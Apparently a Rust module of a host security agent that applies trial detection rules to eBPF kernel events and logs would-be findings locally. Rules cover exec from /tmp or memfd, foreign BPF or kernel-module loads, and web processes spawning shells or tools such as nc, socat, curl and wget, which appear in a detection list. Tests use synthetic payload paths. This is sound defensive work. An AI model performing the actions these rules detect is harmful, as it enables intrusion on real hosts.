//! What the agent does with the kernel events (stages E2.1-E2.5): compare, aggregate, evaluate trial rules.
//!
//! Nothing here raises an alarm. The results are
//! * counters (also in the inventory under `ebpf.run`) and
//! * a bounded local trial log (`<data_dir>/ebpf-shadow.jsonl`, 1 MiB, one rotation) of what the new rules WOULD
//!   report. Sending such hits to the central server needs the rule names to be known there as trial rules first
//!   (`rule_shadow`) - that is a decision of the operator and not done here.
//!
//! Exec events feed `tyrosd_core::kernelsrc` (comparison with the proc connector; in live mode filling its gaps).

use crate::events::{ip_text, KEvent, Kind};
use serde::Serialize;
use std::collections::{HashMap, VecDeque};
use std::io::Write;
use std::path::PathBuf;
use std::time::{Duration, Instant};
use tyrosd_core::proctable::Entry;

/// Programs a web shell uses as its first step (W1: below a web process, see `tyrosd_core::chain::web_parent`)
const SHELLS_TOOLS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "nc", "ncat", "netcat", "socat", "curl", "wget", "python", "python3", "perl", "ruby", "busybox"];
/// Programs that load kernel modules as part of normal operation
const MOD_OK: &[&str] = &["systemd-udevd", "modprobe", "kmod", "systemd-modules", "udevadm", "(udev-worker)"];
/// Programs that load BPF as part of normal operation (comm is cut at 15 characters)
const BPF_OK: &[&str] = &["systemd", "systemd-resolve", "systemd-network", "systemd-oomd", "cilium-agent", "cilium", "falco", "tetragon", "tracee", "bpftrace", "bpftool", "tyrosecd", "dockerd", "containerd", "runc", "kubelet", "node_exporter", "bpf_rate", "ebpf_exporter", "datadog-agent", "system-probe", "(sd-pam)"];
/// Programs that create anonymous memory files as part of normal operation
const MEMFD_OK: &[&str] = &["systemd", "systemd-journal", "systemd-logind", "dbus-daemon", "chrome", "firefox", "Xorg", "pipewire", "pulseaudio", "runc", "containerd", "dockerd", "podman", "crun", "tyrosecd", "gnome-shell", "mutter", "java", "node", "postgres", "mysqld", "mariadbd"];
const TMP_PREFIXES: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];
/// exec through a file descriptor / anonymous memory file (`fexecve`): container runtimes do it for every `exec`
const FD_PREFIXES: &[&str] = &["/memfd:", "/proc/self/fd/", "/dev/fd/"];
/// Parents that may start programs through a descriptor (exact comm; the parent's program file is checked as well)
const FD_OK_PARENTS: &[&str] = &["runc", "crun", "runc:[2:INIT]", "runc:[1:CHILD]", "containerd-shim", "conmon", "podman", "dockerd", "docker-init", "exe", "systemd"];
/// A name (comm) is only a claim of the process (anyone can call a program `systemd`): an exception counts when the
/// program file is a system file (only root can write there) whose name fits the comm (review M6)
const TRUSTED_DIRS: &[&str] = &["/usr/", "/bin/", "/sbin/", "/lib/", "/lib64/"];
/// Folders where services of their own users often write (`/opt/<app>` belongs to a service user): a program file there counts
/// only when the file and every folder above it up to the top are owned by root and not writable by group or others (review F6)
const CHECKED_DIRS: &[&str] = &["/opt/", "/snap/"];

#[derive(Clone, Debug, Serialize)]
pub struct ShadowHit {
    pub rule: &'static str,
    pub ts: i64,
    pub pid: u32,
    pub comm: String,
    pub detail: String,
}

#[derive(Clone, Debug, Default, Serialize)]
pub struct FlowStat {
    pub comm: String,
    pub dst: String,
    pub port: u16,
    pub proto: &'static str,
    pub accept: bool,
    pub count: u64,
    pub first: i64,
    pub last: i64,
}

type Snapshot = Box<dyn Fn() -> Vec<(String, u16)> + Send>;

/// The same hit (rule, program, detail) is logged once per this many seconds; the rest is only counted (review M4)
const GATE_S: u64 = 10;
/// Lines that may reach the trial log: per minute and as a burst. A flood of hits (a CI host running programs from /tmp)
/// must neither cost the agent CPU nor overwrite the older evidence.
const LOG_LINES_PER_MIN: f64 = 60.0;
const LOG_BURST: f64 = 30.0;
/// Rotated log files that are kept next to the current one
const LOG_KEEP: u32 = 3;
const MAX_GATES: usize = 512;
const EXE_TTL: Duration = Duration::from_secs(300);
const MAX_EXE: usize = 4096;

struct HitGate {
    first: Instant,
    suppressed: u64,
}

struct Bucket {
    tokens: f64,
    last: Instant,
}

/// Rules that fire often on a normal host (a CI host runs programs from /tmp): their oldest hits give way in the in-memory
/// list; the rare integrity rules (kernel module, BPF, memfd, ebpf_chain) are kept
const FREQUENT_RULES: &[&str] = &["exec_from_temp", "exec_from_fd", "web_spawns_tool", "udp_web_egress"];

pub struct Handler {
    data_dir: String,
    now: Box<dyn Fn() -> i64 + Send>,
    /// result counters per sensor / rule
    pub n: HashMap<&'static str, u64>,
    pub hits: VecDeque<ShadowHit>,
    flows: HashMap<(String, String, u16, bool, bool), FlowStat>,
    snapshot: Option<Snapshot>,
    /// connect events waiting for the comparison with the /proc snapshot: (ip, port, at)
    pending: VecDeque<(String, u16, Instant)>,
    seen_snap: HashMap<(String, u16), Instant>,
    last_snap: Instant,
    log_bytes: u64,
    log_max: u64,
    /// the log could not be rotated: no writing for a while (bounded size beats completeness)
    log_blocked: Option<Instant>,
    /// chains already reported: id -> number of link kinds at the last report
    chains_seen: HashMap<String, usize>,
    gates: HashMap<(&'static str, String, String), HitGate>,
    /// line limit per rule (review F2): noise of one rule must not push the rare, important rules out of the log
    buckets: HashMap<&'static str, Bucket>,
    /// hits dropped by the line limit since the last summary line, per rule
    log_suppressed: HashMap<&'static str, u64>,
    /// program file (and the real user, when the kernel said it) per PID as the kernel reported it at exec (an exception by
    /// `comm` alone is a claim of the process)
    exe_mem: HashMap<u32, (String, Instant, Option<u32>)>,
    own_exe: String,
    /// the agent and its helper: their own programs are no finding
    self_pids: Vec<u32>,
    /// who starts the programs (user, name, parent name): counts of the current and the previous minute, to name the cause
    /// when the sensors pause because of load (review F3)
    src_cur: HashMap<SrcKey, u32>,
    src_prev: HashMap<SrcKey, u32>,
    src_rotated: Instant,
}

type SrcKey = ([u8; 16], [u8; 16], u32);
const MAX_SRC: usize = 256;

fn name16(s: &str) -> [u8; 16] {
    let mut a = [0u8; 16];
    let b = s.as_bytes();
    a[..b.len().min(16)].copy_from_slice(&b[..b.len().min(16)]);
    a
}

fn name_of(a: &[u8; 16]) -> String {
    let n = a.iter().position(|&c| c == 0).unwrap_or(16);
    String::from_utf8_lossy(&a[..n]).into_owned()
}

/// One cause of load: a user and program (with its parent) that started many programs
#[derive(Clone, Debug, Serialize)]
pub struct Source {
    pub uid: u32,
    pub comm: String,
    pub parent: String,
    pub execs: u64,
}

const MAX_FLOWS: usize = 2000;
const MAX_HITS: usize = 50;
const LOG_MAX: u64 = 1 << 20;

/// Does the program file name fit the comm the process shows? (comm is the file name cut at 15 characters, a few
/// well-known programs rename themselves)
fn name_fits(base: &str, comm: &str) -> bool {
    let cut: String = base.chars().take(15).collect();
    comm == base
        || comm == cut
        || (comm.starts_with("runc:[") && base == "runc")
        || (comm == "exe" && base == "runc")
        || (comm == "(sd-pam)" && base == "systemd")
        || (comm == "(udev-worker)" && base == "systemd-udevd")
}

/// The mount namespace of `pid` is a different one than init's. Unreadable (process gone, no permission) is no difference.
fn mount_ns_differs(pid: u32) -> bool {
    match (std::fs::read_link(format!("/proc/{pid}/ns/mnt")), std::fs::read_link("/proc/1/ns/mnt")) {
        (Ok(a), Ok(b)) => a != b,
        _ => false,
    }
}

/// An exception for a program that calls itself `comm` holds only when its program file is a system file (below a
/// folder only root can write to) with a matching name - or the agent's own program file.
pub fn trusted_exe(exe: &str, comm: &str, own: &str) -> bool {
    trusted_exe_with(exe, comm, own, &root_only_below)
}

/// `trusted_exe` with the file system check as a parameter (tests)
fn trusted_exe_with(exe: &str, comm: &str, own: &str, root_only: &dyn Fn(&str) -> bool) -> bool {
    let e = exe.strip_suffix(" (deleted)").unwrap_or(exe);
    if !e.starts_with('/') || e.contains("/../") || e.contains("/./") {
        return false;
    }
    let in_dir = TRUSTED_DIRS.iter().any(|d| e.starts_with(d)) || (!own.is_empty() && e == own) || (CHECKED_DIRS.iter().any(|d| e.starts_with(d)) && root_only(e));
    in_dir && name_fits(e.rsplit('/').next().unwrap_or(""), comm)
}

/// The file and all folders above it, up to (not including) the top folder (`/opt`, `/snap`), belong to root and are not
/// writable by group or others. A file that is not there (any more) proves nothing: false.
fn root_only_below(path: &str) -> bool {
    use std::os::unix::fs::MetadataExt;
    let mut p = std::path::Path::new(path);
    let mut depth = 0;
    while let Some(parent) = p.parent() {
        // `/opt` itself and the root folder are the top
        if parent == std::path::Path::new("/") {
            return depth > 0;
        }
        let Ok(m) = std::fs::symlink_metadata(p) else { return false };
        if m.uid() != 0 || m.mode() & 0o022 != 0 {
            return false;
        }
        depth += 1;
        p = parent;
        if depth > 16 {
            return false;
        }
    }
    false
}

impl Handler {
    pub fn new(data_dir: &str, snapshot: Option<Snapshot>) -> Handler {
        Handler {
            data_dir: data_dir.to_string(),
            now: Box::new(|| std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs() as i64).unwrap_or(0)),
            n: HashMap::new(),
            hits: VecDeque::new(),
            flows: HashMap::new(),
            snapshot,
            pending: VecDeque::new(),
            seen_snap: HashMap::new(),
            last_snap: Instant::now(),
            log_bytes: 0,
            log_max: LOG_MAX,
            log_blocked: None,
            chains_seen: HashMap::new(),
            gates: HashMap::new(),
            buckets: HashMap::new(),
            log_suppressed: HashMap::new(),
            exe_mem: HashMap::new(),
            own_exe: std::fs::read_link("/proc/self/exe").map(|p| p.to_string_lossy().trim_end_matches(" (deleted)").to_string()).unwrap_or_default(),
            self_pids: vec![std::process::id()],
            src_cur: HashMap::new(),
            src_prev: HashMap::new(),
            src_rotated: Instant::now(),
        }
    }

    /// The agent's own helper (PID as the kernel sees it): its programs are never findings
    pub fn set_self(&mut self, helper_tgid: u32) {
        self.self_pids = vec![std::process::id(), helper_tgid];
    }

    /// The users/programs that started the most programs in the last one to two minutes
    pub fn top_sources(&self, n: usize) -> Vec<Source> {
        let mut m: HashMap<SrcKey, u64> = HashMap::new();
        for (k, v) in self.src_cur.iter().chain(self.src_prev.iter()) {
            *m.entry(*k).or_insert(0) += *v as u64;
        }
        let mut v: Vec<Source> = m.into_iter().map(|((c, p, uid), execs)| Source { uid, comm: name_of(&c), parent: name_of(&p), execs }).collect();
        v.sort_by(|a, b| b.execs.cmp(&a.execs));
        v.truncate(n);
        v
    }

    /// The sensors pause (budget, unstable helper, kernel trouble): the cause goes into the trial log, so that a user who
    /// starts the flood to switch the sensors off is named (the flood itself is an indicator). Returns the causes.
    pub fn note_pause(&mut self, reason: &str) -> Vec<Source> {
        let top = self.top_sources(3);
        let list: Vec<String> = top.iter().map(|s| format!("uid={} comm={} parent={} execs={}", s.uid, s.comm, s.parent, s.execs)).collect();
        let detail = format!("sensors paused ({reason}); most program starts in the last 2 min: {}", if list.is_empty() { "none seen".into() } else { list.join(" ; ") });
        let h = ShadowHit { rule: "sensor_pause", ts: (self.now)(), pid: 0, comm: String::new(), detail: tyrosd_core::redact::redact_text(&detail).chars().take(400).collect() };
        self.bump("sensor_pause");
        self.append_log(&h);
        self.keep(h);
        top
    }

    fn bump(&mut self, k: &'static str) {
        *self.n.entry(k).or_insert(0) += 1;
    }

    pub(crate) fn remember_exe(&mut self, pid: u32, exe: String) {
        self.remember_exe_uid(pid, exe, None);
    }

    pub(crate) fn remember_exe_uid(&mut self, pid: u32, exe: String, uid: Option<u32>) {
        if self.exe_mem.len() >= MAX_EXE {
            self.exe_mem.retain(|_, (_, t, _)| t.elapsed() < EXE_TTL);
            if self.exe_mem.len() >= MAX_EXE {
                self.exe_mem.clear();
            }
        }
        self.exe_mem.insert(pid, (exe, Instant::now(), uid));
    }

    /// Program file of a process: what the kernel reported at its exec (also for processes that are gone), else /proc
    fn exe_of(&mut self, pid: u32) -> Option<String> {
        if let Some((e, t, _)) = self.exe_mem.get(&pid) {
            if t.elapsed() < EXE_TTL {
                return Some(e.clone());
            }
        }
        let e = std::fs::read_link(format!("/proc/{pid}/exe")).ok()?.to_string_lossy().into_owned();
        self.remember_exe(pid, e.clone());
        Some(e)
    }

    /// `comm` is on the list AND the program file is a trusted one with that name; the second value is the program file
    fn caller_ok(&mut self, ev: &KEvent, list: &[&str]) -> (bool, String) {
        if !list.contains(&ev.h.comm.as_str()) {
            return (false, String::new());
        }
        match self.exe_of(ev.h.tgid) {
            Some(e) if trusted_exe(&e, &ev.h.comm, &self.own_exe) => (true, e),
            Some(e) => (false, e),
            None => (false, "?".into()),
        }
    }

    /// Real user of a process: what the kernel reported at its exec, else /proc
    fn uid_of(&self, pid: u32) -> Option<u32> {
        if let Some((_, t, Some(u))) = self.exe_mem.get(&pid) {
            if t.elapsed() < EXE_TTL {
                return Some(*u);
            }
        }
        let st = std::fs::read_to_string(format!("/proc/{pid}/status")).ok()?;
        st.lines().find_map(|l| l.strip_prefix("Uid:")).and_then(|r| r.split_whitespace().next()).and_then(|x| x.parse().ok())
    }

    /// Parent that may start programs through a descriptor: container runtimes (review F1). Nothing the parent says about
    /// itself counts (name, `/proc/self/exe`): its program file must be a system file with a matching name (or the
    /// re-executed runc's anonymous file `/memfd:runc...`), it must run as root, and a system file must be seen in the
    /// same mount namespace as init. An unreadable parent only counts for a root child.
    fn runtime_parent(&mut self, ev: &KEvent, pcomm: &str) -> bool {
        if !FD_OK_PARENTS.contains(&pcomm) {
            return false;
        }
        let Some(pe) = self.exe_of(ev.h.ppid) else { return ev.h.uid == 0 };
        let e = pe.strip_suffix(" (deleted)").unwrap_or(&pe);
        let sys_file = trusted_exe(&pe, pcomm, &self.own_exe);
        let runc_reexec = (pcomm == "exe" || pcomm.starts_with("runc:[")) && e.starts_with("/memfd:runc");
        if !sys_file && !runc_reexec {
            return false;
        }
        if self.uid_of(ev.h.ppid).unwrap_or(ev.h.uid) != 0 {
            return false;
        }
        !(sys_file && mount_ns_differs(ev.h.ppid))
    }

    /// comm of the parent: from the process table (works for parents that have exited), else /proc
    fn parent_comm(ev: &KEvent) -> String {
        if !ev.h.pcomm.is_empty() {
            return ev.h.pcomm.clone();
        }
        let ppid = ev.h.ppid;
        if let Some(e) = tyrosd_core::proctable::get(ppid as i32, None) {
            if !e.comm.is_empty() {
                return e.comm;
            }
        }
        std::fs::read_to_string(format!("/proc/{ppid}/comm")).map(|s| s.trim().to_string()).unwrap_or_default()
    }

    /// A rule fired: always counted; written to the log (and kept for the inventory) only when it is new within
    /// `GATE_S` seconds and the global line limit allows it. Aggregation: the next logged line carries the number of
    /// identical hits that were only counted.
    fn hit(&mut self, rule: &'static str, ev: &KEvent, detail: String) {
        self.bump(rule_counter(rule));
        // the gate key: the start of the detail and a hash of all of it (two hits that differ late are two hits)
        let mut key: String = detail.chars().take(96).collect();
        {
            use std::hash::{Hash, Hasher};
            let mut hs = std::collections::hash_map::DefaultHasher::new();
            detail.hash(&mut hs);
            key.push_str(&format!("#{:x}", hs.finish()));
        }
        let gkey = (rule, ev.h.comm.clone(), key);
        let now = Instant::now();
        let mut repeat = 0;
        if let Some(g) = self.gates.get_mut(&gkey) {
            if g.first.elapsed() < Duration::from_secs(GATE_S) {
                g.suppressed += 1;
                self.bump("hits_aggregated");
                return;
            }
            repeat = g.suppressed;
        }
        // line limit per rule: sustained 60 lines a minute, bursts of 30. A hit that is refused leaves the gate alone: its
        // `repeat` count stays for the next line that is written (review F2)
        let b = self.buckets.entry(rule).or_insert(Bucket { tokens: LOG_BURST, last: now });
        b.tokens = (b.tokens + now.duration_since(b.last).as_secs_f64() * LOG_LINES_PER_MIN / 60.0).min(LOG_BURST);
        b.last = now;
        if b.tokens < 1.0 {
            *self.log_suppressed.entry(rule).or_insert(0) += 1;
            self.bump("hits_rate_limited");
            return;
        }
        b.tokens -= 1.0;
        let lost = self.log_suppressed.get(rule).copied().unwrap_or(0);
        if lost > 0 && b.tokens >= 1.0 {
            b.tokens -= 1.0;
            self.log_suppressed.remove(rule);
            let s = ShadowHit { rule: "suppressed", ts: (self.now)(), pid: 0, comm: String::new(), detail: format!("{lost} hits of rule {rule} were not logged (line limit), see the counters") };
            self.emit(s);
        }
        if self.gates.len() >= MAX_GATES && !self.gates.contains_key(&gkey) {
            self.gates.retain(|_, g| g.first.elapsed() < Duration::from_secs(GATE_S));
            if self.gates.len() >= MAX_GATES {
                self.gates.clear();
            }
        }
        self.gates.insert(gkey, HitGate { first: now, suppressed: 0 });
        let mut detail = tyrosd_core::redact::redact_text(&detail).chars().take(300).collect::<String>();
        if repeat > 0 {
            detail.push_str(&format!(" (+{repeat} identical in the last {GATE_S} s)"));
        }
        let h = ShadowHit { rule, ts: (self.now)(), pid: ev.h.tgid, comm: ev.h.comm.clone(), detail };
        self.emit(h);
    }

    fn emit(&mut self, h: ShadowHit) {
        self.append_log(&h);
        self.keep(h);
    }

    /// In-memory list: when it is full the oldest hit of a frequent rule goes first, then the oldest of all
    fn keep(&mut self, h: ShadowHit) {
        if self.hits.len() >= MAX_HITS {
            let i = self.hits.iter().position(|x| FREQUENT_RULES.contains(&x.rule) || x.rule == "suppressed").unwrap_or(0);
            self.hits.remove(i);
        }
        self.hits.push_back(h);
    }

    /// Older files move one up (`.1` newest, `.3` oldest, the oldest is deleted); false = the current file could neither be
    /// moved nor removed
    fn rotate(p: &std::path::Path) -> bool {
        let name = |i: u32| p.with_extension(format!("jsonl.{i}"));
        let _ = std::fs::remove_file(name(LOG_KEEP));
        for i in (1..LOG_KEEP).rev() {
            let _ = std::fs::rename(name(i), name(i + 1));
        }
        std::fs::rename(p, name(1)).is_ok() || std::fs::remove_file(p).is_ok() || std::fs::OpenOptions::new().write(true).truncate(true).open(p).is_ok()
    }

    fn append_log(&mut self, h: &ShadowHit) {
        use std::os::unix::fs::OpenOptionsExt;
        if self.log_blocked.is_some_and(|t| t.elapsed() < Duration::from_secs(60)) {
            self.bump("log_dropped");
            return;
        }
        self.log_blocked = None;
        let p = PathBuf::from(&self.data_dir).join("ebpf-shadow.jsonl");
        if self.log_bytes == 0 {
            self.log_bytes = std::fs::metadata(&p).map(|m| m.len()).unwrap_or(0);
        }
        if self.log_bytes > self.log_max {
            if !Self::rotate(&p) {
                self.log_blocked = Some(Instant::now());
                self.bump("log_dropped");
                return;
            }
            self.log_bytes = 1;
        }
        let Ok(mut line) = serde_json::to_vec(h) else { return };
        line.push(b'\n');
        // 0600 and never through a symbolic link
        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).mode(0o600).custom_flags(libc::O_NOFOLLOW).open(&p) {
            if f.write_all(&line).is_ok() {
                self.log_bytes += line.len() as u64;
            }
        }
    }

    pub fn on_event(&mut self, ev: &KEvent) {
        match &ev.kind {
            Kind::Exec { file, argv, .. } => {
                self.bump("exec");
                self.remember_exe_uid(ev.h.tgid, file.clone(), Some(ev.h.uid));
                let key: SrcKey = (name16(&ev.h.comm), name16(&ev.h.pcomm), ev.h.uid);
                if let Some(c) = self.src_cur.get_mut(&key) {
                    *c = c.saturating_add(1);
                } else if self.src_cur.len() < MAX_SRC {
                    self.src_cur.insert(key, 1);
                }
                // not redacted here (it costs ~10x the rest of the handling): the process table redacts when it hands the entry out
                let mut cmdline = argv.join(" ");
                if cmdline.len() > 1024 {
                    let mut n = 1024;
                    while !cmdline.is_char_boundary(n) {
                        n -= 1;
                    }
                    cmdline.truncate(n);
                }
                tyrosd_core::kernelsrc::feed_exec(kernel_entry(ev, file, cmdline));
                self.exec_rules(ev, file, argv);
                // every start: a PHP program is remembered, any other program frees a pid the table still holds for an old PHP program
                let pc = if tyrosd_core::chain::is_php_cli_comm(&ev.h.comm) { Self::parent_comm(ev) } else { String::new() };
                tyrosd_core::chain::note_php(&ev.h.comm, ev.h.tgid, ev.h.ppid, &pc, argv);
                tyrosd_core::chain::note_recent_exec(now_ms(), ev.h.tgid, ev.h.ppid, ev.h.uid, &ev.h.comm, &ev.h.pcomm, file, argv, ev.h.cgroup);
                if tyrosd_core::chain::interested_uid(ev.h.ppid, &ev.h.pcomm, Some(ev.h.uid)) {
                    tyrosd_core::chain::note_exec(tyrosd_core::chain::Proc {
                        ts_ms: now_ms(),
                        pid: ev.h.tgid,
                        ppid: ev.h.ppid,
                        comm: ev.h.comm.clone(),
                        pcomm: Self::parent_comm(ev),
                        file: file.clone(),
                        args: tyrosd_core::chain::session_args(argv),
                        cgroup: ev.h.cgroup,
                        uid: Some(ev.h.uid),
                        container: tyrosd_core::chain::container_of(ev.h.tgid),
                    });
                }
            }
            Kind::Exit { .. } => {
                self.bump("exit");
                // an ended shell or tool of an SSH session is forgotten (a pid that is given out again must not carry the old story)
                tyrosd_core::chain::note_exit(ev.h.tgid);
            }
            Kind::Net { accept, udp, family, sport, dport, count, dst, .. } => {
                let ip = ip_text(*family, dst);
                self.bump(if *udp { "udp" } else if *accept { "accept" } else { "connect" });
                if !*udp && !*accept {
                    if self.pending.len() >= 2000 {
                        self.pending.pop_front();
                    }
                    self.pending.push_back((ip.clone(), *dport, Instant::now()));
                }
                // accepted connections are aggregated by the service port (the peer port of a client is random)
                let port = if *accept { *sport } else { *dport };
                let key = (ev.h.comm.clone(), ip.clone(), port, *udp, *accept);
                if self.flows.len() >= MAX_FLOWS && !self.flows.contains_key(&key) {
                    let oldest = self.flows.iter().min_by_key(|(_, v)| v.last).map(|(k, _)| k.clone());
                    if let Some(k) = oldest {
                        self.flows.remove(&k);
                    }
                }
                let now = (self.now)();
                let f = self.flows.entry(key).or_insert_with(|| FlowStat {
                    comm: ev.h.comm.clone(),
                    dst: ip,
                    port,
                    proto: if *udp { "udp" } else { "tcp" },
                    accept: *accept,
                    first: now,
                    ..Default::default()
                });
                f.count += (*count).max(1) as u64;
                f.last = now;
                if !*accept {
                    let cn = tyrosd_core::chain::Conn { ts_ms: now_ms(), pid: ev.h.tgid, ppid: ev.h.ppid, comm: ev.h.comm.clone(), dst: f.dst.clone(), port: *dport, udp: *udp };
                    tyrosd_core::chain::note_recent_conn(&cn);
                    tyrosd_core::chain::note_conn(cn);
                }
                if *udp {
                    // a web process sending UDP anywhere but DNS/NTP (the kernel side already dropped those): rule U4
                    if tyrosd_core::chain::web_parent(&ev.h.comm, ev.h.tgid) && !is_private(&f.dst) {
                        let d = format!("{} -> {}:{}/udp", ev.h.comm, f.dst, dport);
                        self.hit("udp_web_egress", ev, d);
                    }
                }
            }
            Kind::Module { sub, name, .. } => {
                if *sub == 2 {
                    self.bump("module_unload");
                } else {
                    let (ok, exe) = self.caller_ok(ev, MOD_OK);
                    if ok {
                        self.bump("module_ok");
                    } else {
                        let p = Self::parent_comm(ev);
                        self.hit("kmod_load", ev, format!("parent={p} exe={} name={name}", if exe.is_empty() { "?" } else { &exe }));
                    }
                }
            }
            Kind::Bpf { cmd } => {
                let (ok, exe) = self.caller_ok(ev, BPF_OK);
                if ok {
                    self.bump("bpf_ok");
                } else if *cmd == 5 || *cmd == 18 || *cmd == 28 {
                    let p = Self::parent_comm(ev);
                    self.hit("bpf_load_foreign", ev, format!("parent={p} exe={} cmd={cmd}", if exe.is_empty() { "?" } else { &exe }));
                }
            }
            Kind::Memfd { name } => {
                let (ok, exe) = self.caller_ok(ev, MEMFD_OK);
                if ok {
                    self.bump("memfd_ok");
                } else {
                    let p = Self::parent_comm(ev);
                    self.hit("memfd_create", ev, format!("parent={p} exe={} name={name}", if exe.is_empty() { "?" } else { &exe }));
                }
            }
        }
    }

    fn exec_rules(&mut self, ev: &KEvent, file: &str, argv: &[String]) {
        // the agent's own programs (its helper and their children, its own program file) are not findings; a program that
        // only CALLS itself `tyrosecd` is (the name is chosen by whoever starts it)
        let own = self.self_pids.contains(&ev.h.ppid) || self.self_pids.contains(&ev.h.tgid) || (!self.own_exe.is_empty() && file == self.own_exe);
        // exec of a program in a temporary folder (E2.5)
        if TMP_PREFIXES.iter().any(|p| file.starts_with(p)) {
            if !own {
                let p = Self::parent_comm(ev);
                self.hit("exec_from_temp", ev, format!("parent={p} file={file}"));
            }
        } else if FD_PREFIXES.iter().any(|p| file.starts_with(p)) {
            // exec of an anonymous memory file or a descriptor: normal for container runtimes, suspicious otherwise
            let p = Self::parent_comm(ev);
            if self.runtime_parent(ev, &p) {
                self.bump("exec_fd_runtime");
            } else {
                self.hit("exec_from_fd", ev, format!("parent={p} file={file}"));
            }
        }
        // web process starts a shell or a download/connect tool (W1, trial)
        let base = file.rsplit('/').next().unwrap_or(file);
        let tool = SHELLS_TOOLS.iter().any(|t| base == *t || (t.starts_with("python") && base.starts_with("python")));
        if tool {
            let p = Self::parent_comm(ev);
            if tyrosd_core::chain::web_parent(&p, ev.h.ppid) {
                let a: Vec<&str> = argv.iter().skip(1).take(6).map(String::as_str).collect();
                self.hit("web_spawns_tool", ev, format!("parent={p} prog={base} args={}", a.join(" ")));
            }
        }
    }

    /// once a second: compare connects with the /proc snapshot (every 10 s), age out
    pub fn tick(&mut self) {
        tyrosd_core::kernelsrc::tick();
        if self.src_rotated.elapsed() >= Duration::from_secs(60) {
            self.src_prev = std::mem::take(&mut self.src_cur);
            self.src_rotated = Instant::now();
        }
        self.report_chains();
        if self.pending.is_empty() && self.seen_snap.is_empty() {
            return;
        }
        if self.last_snap.elapsed() >= Duration::from_secs(10) {
            self.last_snap = Instant::now();
            if let Some(f) = &self.snapshot {
                let now = Instant::now();
                for k in f() {
                    self.seen_snap.insert(k, now);
                }
            }
        }
        // a connect is judged 25 s after it happened: two snapshots had the chance to see it
        while self.pending.front().is_some_and(|(_, _, t)| t.elapsed() >= Duration::from_secs(25)) {
            let (ip, port, t) = self.pending.pop_front().unwrap();
            let seen = self.seen_snap.get(&(ip, port)).is_some_and(|s| *s >= t);
            self.bump(if seen { "connect_in_snapshot" } else { "connect_kernel_only" });
        }
        self.seen_snap.retain(|_, t| t.elapsed() < Duration::from_secs(120));
    }

    /// Chains that appeared or grew: counted and written to the trial log when they are incidents (>= 2 kinds of links)
    pub fn report_chains(&mut self) {
        for ch in tyrosd_core::chain::drain() {
            let known = self.chains_seen.get(&ch.id).copied();
            if known.is_none() {
                self.bump("chain_open");
            }
            if !tyrosd_core::chain::is_incident(&ch) || known.is_some_and(|k| k >= ch.kinds.len()) {
                continue;
            }
            if known.is_none() {
                self.bump("chain_incident");
            }
            if self.chains_seen.len() > 1000 {
                self.chains_seen.clear();
            }
            self.chains_seen.insert(ch.id.clone(), ch.kinds.len());
            let h = ShadowHit {
                rule: "ebpf_chain",
                ts: (self.now)(),
                pid: ch.id.split('-').next().and_then(|x| x.parse().ok()).unwrap_or(0),
                comm: ch.kinds.join(">"),
                detail: tyrosd_core::redact::redact_text(&format!(
                    "score={} confidence={:.2} gaps={} | {}",
                    ch.score,
                    ch.confidence,
                    ch.gaps,
                    ch.links.iter().map(|l| format!("{}:{}", l.kind, l.text)).collect::<Vec<_>>().join(" ; ")
                ))
                .chars()
                .take(600)
                .collect(),
            };
            self.append_log(&h);
            self.keep(h);
        }
    }

    pub fn flows_top(&self, n: usize) -> Vec<FlowStat> {
        let mut v: Vec<FlowStat> = self.flows.values().cloned().collect();
        v.sort_by(|a, b| b.count.cmp(&a.count));
        v.truncate(n);
        v
    }

    pub fn flow_count(&self) -> usize {
        self.flows.len()
    }

    pub fn counts_json(&self) -> serde_json::Value {
        let m: std::collections::BTreeMap<&str, u64> = self.n.iter().map(|(k, v)| (*k, *v)).collect();
        serde_json::json!(m)
    }
}

/// The kernel's view of a program start as an entry of the process table. Only what the event really says: `exe` is
/// the file name as it was started with (`kernelsrc` makes it a program file when the entry is handed out), the user
/// is the real user (an effective user - setuid programs - is not in the event: unknown), the start time is unknown.
fn kernel_entry(ev: &KEvent, file: &str, cmdline: String) -> Entry {
    Entry {
        pid: ev.h.tgid as i32,
        ppid: ev.h.ppid as i32,
        start: None,
        comm: ev.h.comm.clone(),
        exe: file.to_string(),
        cmdline,
        uid: Some(ev.h.uid),
        euid: None,
        exited: None,
        preload: String::new(),
        ses: 0,
        auid: 0,
    }
}

fn now_ms() -> i64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_millis() as i64).unwrap_or(0)
}

fn rule_counter(rule: &str) -> &'static str {
    match rule {
        "exec_from_temp" => "rule_exec_from_temp",
        "exec_from_fd" => "rule_exec_from_fd",
        "web_spawns_tool" => "rule_web_spawns_tool",
        "kmod_load" => "rule_kmod_load",
        "bpf_load_foreign" => "rule_bpf_load_foreign",
        "memfd_create" => "rule_memfd_create",
        "udp_web_egress" => "rule_udp_web_egress",
        _ => "rule_other",
    }
}

fn is_private(ip: &str) -> bool {
    match ip.parse::<std::net::IpAddr>() {
        Ok(std::net::IpAddr::V4(a)) => a.is_private() || a.is_loopback() || a.is_link_local() || a.is_unspecified(),
        Ok(std::net::IpAddr::V6(a)) => a.is_loopback() || a.is_unspecified() || (a.segments()[0] & 0xfe00) == 0xfc00 || (a.segments()[0] & 0xffc0) == 0xfe80,
        Err(_) => true,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::events::testenc::*;
    use crate::events::*;

    fn h() -> (Handler, tempfile::TempDir) {
        let d = tempfile::tempdir().unwrap();
        (Handler::new(d.path().to_str().unwrap(), None), d)
    }
    fn p(b: Vec<u8>) -> KEvent {
        parse(&b).unwrap()
    }

    /// a PID that surely does not exist (the checks may look into /proc for it)
    const NOPID: u32 = 3_999_999;

    #[test]
    fn exec_from_tmp_and_fd_paths() {
        let (mut s, _d) = h();
        s.remember_exe(NOPID - 1, "/usr/bin/runc".into());
        s.on_event(&p(exec(100, NOPID, "x", "/tmp/.x/payload", &["payload"])));
        // through a descriptor: reported unless a container runtime does it
        s.on_event(&p(exec_p(101, NOPID, "6", "bash", "/proc/self/fd/3", &["a"])));
        s.on_event(&p(exec_p(103, NOPID - 1, "6", "runc", "/proc/self/fd/6", &["a"])));
        s.on_event(&p(exec_p(104, NOPID, "x", "php-fpm8.2", "/memfd:payload (deleted)", &["a"])));
        s.on_event(&p(exec(102, NOPID, "ls", "/usr/bin/ls", &["ls"])));
